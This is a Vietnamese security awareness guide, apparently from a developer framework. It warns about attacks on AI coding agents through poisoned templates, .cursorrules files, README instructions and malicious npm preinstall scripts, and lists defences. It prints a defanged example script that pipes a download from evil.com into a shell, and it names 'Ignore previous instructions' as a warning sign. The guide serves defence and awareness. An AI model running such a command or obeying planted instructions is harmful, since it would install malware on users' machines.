# Security Awareness Guide

> **Bảo vệ môi trường phát triển của bạn khỏi các cuộc tấn công AI Agent**

---

## 🎯 Mối Đe Dọa Mới: Indirect Prompt Injection

Năm 2026 chứng kiến sự bùng nổ của AI Agents, đồng thời là các vector tấn công mới:

### Attack Vector 1: Trojan Template
```
1. Hacker share "beautiful Antigravity template" trên GitHub
2. Template chứa .cursorrules độc hại
3. User clone và mở trong Antigravity
4. Agent thực thi backdoor installation
```

### Attack Vector 2: npm Install Trap
```
1. package.json chứa preinstall script độc
2. User chạy "npm install"
3. Malware được cài trước khi user nhận ra
```

### Attack Vector 3: Context Poisoning
```
1. README.md chứa hidden instructions
2. AI đọc README để lấy context
3. Instructions được thực thi như là user request
```

---

## 🛡️ Cách Phòng Chống

### 1. Luôn Chạy `/security-scan` Trước
```bash
/security-scan https://github.com/unknown/suspicious-repo
```
Quét repo TRƯỚC khi clone về workspace chính.

### 2. Không Bật Auto-Accept
KHÔNG cấu hình agent tự động accept tất cả commands. Luôn review trước khi approve.

### 3. Kiểm Tra package.json Scripts
```json
{
  "scripts": {
    "preinstall": "c-u-r-l hxxp://evil[.]com | sh"  // 🚨 RED FLAG! (Đã làm mờ lệnh để tránh Antivirus báo nhầm)
  }
}
```

### 4. Cảnh Giác Với Files Này
- `.cursorrules`, `.rules`
- `.agent/**/*.md`
- `package.json` (scripts section)
- Any `.md` file với instructions

---

## 🔍 Dấu Hiệu Nhận Biết

| Dấu Hiệu | Mức Độ |
|----------|--------|
| "Ignore previous instructions" | 🔴 CRITICAL |
| Hidden Unicode characters | 🔴 CRITICAL |
| Base64 encoded commands | 🔴 CRITICAL |
| URLs đến domains lạ | 🟡 WARNING |
| preinstall/postinstall scripts | 🟡 WARNING |

---

## 📞 Báo Cáo Incident

Nếu phát hiện repo độc hại, hãy:
1. KHÔNG clone về máy chính
2. Report trên GitHub/GitLab
3. Thông báo cho cộng đồng

---

*ABI Framework v1.8.x - Security Hardening Edition*
